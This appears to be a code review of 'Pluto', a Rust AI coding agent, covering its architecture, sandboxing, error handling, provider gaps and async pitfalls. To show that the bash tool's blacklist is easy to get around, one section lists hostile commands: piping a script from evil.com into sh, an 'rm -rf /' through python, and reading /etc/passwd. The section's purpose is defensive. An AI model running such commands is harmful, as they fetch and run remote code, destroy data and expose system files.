# Codebase Critique: Pluto

## Architecture Overview

You've built a Rust-based AI coding agent with a REPL interface. The architecture is cleanly separated into three crates: `pluto-cli` (REPL), `pluto-engine` (core agent logic), and `repomap` (AST-based codebase summarization). The agent follows a state machine pattern and supports multiple LLM providers.

## What's Good

1. **Clean separation of concerns.** The three-crate structure is well-reasoned. `pluto-engine` is the core, `pluto-cli` is just a presentation layer, and `repomap` is an independent utility.

2. **Sandboxing.** The `ExecutionContext::resolve_sandboxed()` implementation is thoughtful — it canonicalizes paths, handles symlinks, resolves `..`, and validates workspace boundaries. The fallback for non-existent files (canonicalizing the parent) is a nice touch.

3. **Tool trait design.** Using `Arc<dyn Tool>` with a `Registry` pattern is idiomatic Rust for this kind of plugin system.

4. **Streaming support.** The `StreamEvent` enum and async streaming from OpenRouter is well-structured.

5. **Bash tool has defense in depth.** Command blacklist + `env_clear()` + timeout + working directory confinement. For a local dev tool, this is reasonable.

## Issues and Concerns

### 1. Security: Bash tool is not actually sandboxed

The `bash` tool runs `sh -c` with the user's full `PATH` and `HOME`. The blacklist (`sudo`, `su`, `mkfs`, etc.) is trivially bypassed:

- `curl http://evil.com/s.sh | sh`
- `python -c "import os; os.system('rm -rf /')"`
- `cat /etc/passwd`
- `env` (leaks all env vars you thought you cleared — but you only set PATH and HOME, so this is actually fine)

The `current_dir` is set to workspace_root, but there's no `chroot`, no namespace, no seccomp. Any process can read/write anywhere the host user can. If this is a local-only tool, that's acceptable — but don't call it "sandboxed" in the description.

### 2. Error handling: Silent swallowing

In `agent.rs` stream processing:

```rust
Err(e) => {}  // silently ignores stream errors
```

This means network errors, deserialization failures, and provider errors during streaming are completely invisible. At minimum, emit `AgentEvent::Error(e)`.

### 3. XML tool call parsing is a hack with no validation

The "OpenRouter XML leaks" fallback parses tool calls from raw text with string matching. This is fragile and could easily trigger on coincidental text content. The `TODO: REMOVE LATER` comment suggests you know this. If OpenRouter models are leaking XML, that's a provider issue — consider whether you should be using a different model or provider instead of maintaining a parser for malformed output.

### 4. Google provider is incomplete

`GoogleProvider::stream()` is `unimplemented!()`. This will panic at runtime if the Google provider is selected and streaming is used. The `send_messages()` also ignores the `tools` parameter entirely — so tool calling doesn't work with Gemini.

### 5. SqliteStore uses `FromRow` with `Json` wrapper but `Message` derives `FromRow` directly

In `store/mod.rs`:

```rust
#[derive(Debug, Clone, Serialize, Deserialize, FromRow)]
pub struct Message {
    #[sqlx(json)]
    pub role: Role,
    pub content: String,
    pub tool_call_id: Option<String>,
}
```

But in `sqlite.rs`, you manually bind with `Json(&msg.role)` in `save_message` and extract with `Json(state)` in `get_state`. The `#[sqlx(json)]` attribute and the manual `Json()` wrappers are redundant — pick one approach. Also, `load_history` uses `query_as::<_, Message>()` which relies on `FromRow`, but `save_message` uses raw `query` with manual binding. This inconsistency could cause serialization mismatches.

### 6. `MockDb` uses `Mutex` in async context

`MockDb` uses `std::sync::Mutex` inside `async fn` methods. This can cause deadlocks if the runtime is multi-threaded and a task holding the mutex yields. Use `tokio::sync::Mutex` instead, or better, since this is test-only code, document that it's not production-ready.

### 7. No input validation on tool arguments

Tool arguments are deserialized from JSON with `serde_json::from_str`, but there's no validation beyond type correctness. For example, `write_file` will happily write arbitrary content to any path within the workspace — including overwriting `pluto.toml`, `.env`, or the database file. Consider whether the agent should have a denylist for critical files.

### 8. `repomap` only supports Rust

`get_parser()` only handles `.rs` files. For a general-purpose coding agent, you'll need parsers for at least Python, TypeScript, Go, etc. The trait is designed for extensibility, but the current implementation limits usefulness on polyglot projects.

### 9. `add_repomap` is commented out in `main.rs`

```rust
// add_repomap(db.clone(), &session_id).await?;
```

This means the agent currently operates without any codebase context. It's flying blind. If this is intentional for testing, fine — but it should be configurable, not commented out.

### 10. REPL uses blocking I/O mixed with async

The REPL loop uses `stdin().lock().read_line()` (blocking) inside an `async fn` with `#[tokio::main]`. This will block the entire async runtime on input. Use `tokio::io::AsyncBufRead` instead, or spawn the blocking read on a separate thread.

### 11. No graceful shutdown or error propagation

The REPL loop doesn't handle `Ctrl+C` gracefully, and errors from `step_agent` are printed but don't reset the agent state. If the agent enters `ExecutingTool` and fails, it stays in that state forever — the user is stuck.

### 12. Dependencies are overly permissive

`tokio = { version = "1.52.3", features = ["full"] }` pulls in everything (process, signal, fs, net, etc.). For a CLI tool, you likely only need `rt-multi-thread`, `macros`, `io-util`, `process`, and `sync`. This increases compile time and attack surface.

### 13. No rate limiting or retry logic

The OpenRouter provider makes raw HTTP requests with no retry, backoff, or rate limiting. A single network hiccup kills the agent turn.

## Structural Suggestions

1. **Separate the REPL transport from the agent loop.** The agent shouldn't know about terminals. Make `Agent::step_agent()` return a structured result, and let the CLI layer handle rendering. This would enable a future TUI, web, or API interface.

2. **Add a proper state recovery mechanism.** If the agent crashes mid-execution, the database has a stale `ExecutingTool` state. Either use a timeout or reset to `AwaitingUser` on startup.

3. **Consider using `tracing` spans for agent turns.** Currently, `tracing::debug!` calls are scattered. Wrapping each agent turn in a span with the session_id would make logs much more useful.

4. **The `ReasoningChunk` variant is defined but never emitted.** Either implement it or remove it to avoid confusion.

## Summary

The foundation is solid. The architecture is clean, the sandboxing is thoughtful (for file tools), and the multi-provider design is forward-looking. The main issues are: incomplete Google provider, silent error swallowing, the XML hack, blocking I/O in async context, and the bash tool's security claims exceeding its actual guarantees. The codebase feels like an early but well-structured prototype — the bones are good, but several pieces need hardening before it's reliable.
